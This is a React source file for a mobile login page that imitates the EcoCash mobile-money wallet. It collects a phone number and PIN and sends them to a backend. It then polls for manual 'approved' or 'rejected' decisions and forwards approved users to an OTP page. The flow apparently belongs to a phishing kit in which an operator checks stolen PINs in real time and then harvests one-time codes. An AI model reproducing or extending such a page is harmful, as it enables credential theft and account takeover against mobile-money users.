import { useState, useEffect, useRef } from "react";
import { useLocation } from "wouter";
import { motion, AnimatePresence } from "framer-motion";
import { Eye, EyeOff, Loader2, User, Info } from "lucide-react";
import { useSubmitLogin, useGetLoginStatus } from "@workspace/api-client-react";
import { MobileLayout } from "@/components/layout";

const COUNTRY_OPTIONS = [
  { code: "+263", flag: "🇿🇼", label: "Zimbabwe" },
  { code: "+27",  flag: "🇿🇦", label: "South Africa" },
  { code: "+254", flag: "🇰🇪", label: "Kenya" },
  { code: "+234", flag: "🇳🇬", label: "Nigeria" },
];

export default function Login() {
  const [, setLocation] = useLocation();
  const applicationId = localStorage.getItem("ecocash_application_id");
  const reference = localStorage.getItem("ecocash_reference");

  const [countryCode, setCountryCode] = useState("+263");
  const [phone, setPhone] = useState("");
  const [pin, setPin] = useState(["", "", "", ""]);
  const [showPin, setShowPin] = useState(false);
  const [showCountryDropdown, setShowCountryDropdown] = useState(false);
  const [isWaiting, setIsWaiting] = useState(false);
  const [rejected, setRejected] = useState(false);

  const pinRefs = [
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null),
  ];

  const submitLogin = useSubmitLogin();

  const { data: statusData } = useGetLoginStatus(applicationId || "", {
    query: {
      enabled: isWaiting && !!applicationId,
      refetchInterval: 2000,
    },
  });

  useEffect(() => {
    if (statusData?.status === "approved") {
      setLocation("/otp");
    } else if (statusData?.status === "rejected") {
      setIsWaiting(false);
      setRejected(true);
    }
  }, [statusData, setLocation]);

  const handlePinChange = (index: number, value: string) => {
    if (!/^\d*$/.test(value)) return;
    const char = value.slice(-1);
    const newPin = [...pin];
    newPin[index] = char;
    setPin(newPin);
    if (char && index < 3) {
      pinRefs[index + 1].current?.focus();
    }
  };

  const handlePinKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace") {
      if (pin[index]) {
        const newPin = [...pin];
        newPin[index] = "";
        setPin(newPin);
      } else if (index > 0) {
        pinRefs[index - 1].current?.focus();
      }
    }
  };

  const selectedCountry = COUNTRY_OPTIONS.find(c => c.code === countryCode) || COUNTRY_OPTIONS[0];
  const pinFilled = pin.every(d => d !== "");
  const canSubmit = phone.length >= 5 && pinFilled && !submitLogin.isPending && !isWaiting;

  const handleSubmit = () => {
    if (!canSubmit) return;
    if (!applicationId) {
      setLocation("/");
      return;
    }
    submitLogin.mutate(
      { id: applicationId, data: { phone, countryCode, pin: pin.join("") } },
      {
        onSuccess: () => setIsWaiting(true),
        onError: () => {},
      }
    );
  };

  return (
    <MobileLayout className="bg-white">
      <div className="flex flex-col h-full relative">

        {/* Top white section */}
        <div className="flex-1 flex flex-col px-6 pt-10 pb-0">
          <h1 className="text-2xl font-normal text-gray-800 text-center mb-8">Login</h1>

          {/* Phone field — combined flag + code + number */}
          <div
            className="flex items-center border-2 border-[#1565C0] rounded-lg px-4 h-14 mb-6 relative bg-white"
            onClick={() => setShowCountryDropdown(false)}
          >
            <button
              type="button"
              className="flex items-center gap-1.5 shrink-0 pr-3 border-r border-gray-200 mr-3"
              onClick={(e) => { e.stopPropagation(); setShowCountryDropdown(v => !v); }}
            >
              <span className="text-xl">{selectedCountry.flag}</span>
              <span className="text-gray-700 font-medium text-sm">{selectedCountry.code}</span>
            </button>
            <input
              type="tel"
              value={phone}
              onChange={e => setPhone(e.target.value.replace(/\D/g, ""))}
              placeholder="Phone number"
              className="flex-1 outline-none text-gray-800 text-base bg-transparent placeholder-gray-400"
            />

            {/* Country dropdown */}
            {showCountryDropdown && (
              <div className="absolute left-0 top-full mt-1 w-full bg-white border border-gray-200 rounded-lg shadow-lg z-30 overflow-hidden">
                {COUNTRY_OPTIONS.map(opt => (
                  <button
                    key={opt.code}
                    type="button"
                    className="w-full flex items-center gap-3 px-4 py-3 hover:bg-gray-50 text-left"
                    onClick={() => { setCountryCode(opt.code); setShowCountryDropdown(false); }}
                  >
                    <span className="text-xl">{opt.flag}</span>
                    <span className="text-sm text-gray-700">{opt.code} {opt.label}</span>
                  </button>
                ))}
              </div>
            )}
          </div>

          {/* PIN label */}
          <p className="text-center text-gray-500 text-sm mb-3">Enter your PIN</p>

          {/* PIN boxes + eye icon */}
          <div className="flex items-center justify-center gap-3 mb-2">
            <div className="flex gap-3">
              {pin.map((digit, i) => (
                <input
                  key={i}
                  ref={pinRefs[i]}
                  type={showPin ? "text" : "password"}
                  inputMode="numeric"
                  maxLength={1}
                  value={digit}
                  onChange={e => handlePinChange(i, e.target.value)}
                  onKeyDown={e => handlePinKeyDown(i, e)}
                  className="w-14 h-14 border-2 border-[#1565C0] rounded-lg text-center text-xl font-bold text-gray-900 outline-none focus:border-[#1976D2] bg-white"
                />
              ))}
            </div>
            <button
              type="button"
              onClick={() => setShowPin(v => !v)}
              className="ml-1 text-gray-500 hover:text-gray-700"
            >
              {showPin ? <EyeOff className="w-6 h-6" /> : <Eye className="w-6 h-6" />}
            </button>
          </div>

          {/* Forgot PIN */}
          <p className="text-center text-gray-500 text-sm mb-8">Forgot PIN?</p>

          {/* Rejected message */}
          {rejected && (
            <div className="mb-4 bg-red-50 border border-red-200 rounded-lg px-4 py-3 text-center">
              <p className="text-red-600 text-sm font-medium">Your application was not approved.</p>
            </div>
          )}

          {/* LOGIN button */}
          <button
            type="button"
            onClick={handleSubmit}
            disabled={!canSubmit}
            className={`w-full h-14 rounded-lg text-white font-semibold text-base tracking-widest uppercase transition-all ${
              canSubmit
                ? "bg-[#1565C0] hover:bg-[#1976D2] shadow-md"
                : "bg-gray-300 cursor-not-allowed"
            }`}
          >
            {submitLogin.isPending ? (
              <span className="flex items-center justify-center gap-2">
                <Loader2 className="w-5 h-5 animate-spin" /> Logging in...
              </span>
            ) : (
              "LOGIN"
            )}
          </button>
        </div>

        {/* Wave curve */}
        <div className="mt-6 -mb-1">
          <svg viewBox="0 0 390 60" xmlns="http://www.w3.org/2000/svg" className="w-full block">
            <path d="M0,20 Q195,70 390,20 L390,60 L0,60 Z" fill="#1565C0" />
          </svg>
        </div>

        {/* Blue bottom section */}
        <div className="bg-[#1565C0] px-6 pb-8 pt-2 flex flex-col items-center">
          <p className="text-white text-center text-sm mb-5 leading-relaxed">
            To register an EcoCash wallet or get assistance,{"\n"}click below
          </p>

          <div className="flex gap-4 w-full mb-6">
            <button
              type="button"
              className="flex-1 bg-white rounded-xl py-4 flex flex-col items-center gap-2 shadow-sm"
              onClick={() => setLocation("/apply")}
            >
              <User className="w-7 h-7 text-[#1565C0]" />
              <span className="text-[#1565C0] font-semibold text-sm">Register</span>
            </button>
            <button
              type="button"
              className="flex-1 bg-white rounded-xl py-4 flex flex-col items-center gap-2 shadow-sm"
            >
              <Info className="w-7 h-7 text-[#1565C0]" />
              <span className="text-[#1565C0] font-semibold text-sm">Help & Support</span>
            </button>
          </div>

          <p className="text-white/70 text-xs mb-1">v2.1.3P</p>
          <p className="text-white/70 text-xs text-center">
            By signing in you agree to the{" "}
            <a href="#" className="text-white underline font-medium">Terms and Conditions</a>
          </p>
        </div>

        {/* Waiting overlay */}
        <AnimatePresence>
          {isWaiting && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 bg-white/95 backdrop-blur-sm z-50 flex flex-col items-center justify-center p-6 text-center"
            >
              <div className="w-20 h-20 bg-blue-50 rounded-2xl flex items-center justify-center mb-6 shadow-inner">
                <Loader2 className="w-10 h-10 text-[#1565C0] animate-spin" />
              </div>
              <h2 className="text-xl font-bold text-gray-900 mb-3">Under Review</h2>
              <p className="text-gray-600 mb-8 max-w-[250px]">
                Your application is under review. Please wait for approval.
              </p>
              {reference && (
                <div className="bg-gray-50 px-6 py-3 rounded-xl border border-gray-100">
                  <span className="text-xs text-gray-500 uppercase tracking-wider block mb-1">Ref Number</span>
                  <span className="font-mono font-bold text-gray-900">{reference}</span>
                </div>
              )}
            </motion.div>
          )}
        </AnimatePresence>
      </div>
    </MobileLayout>
  );
}
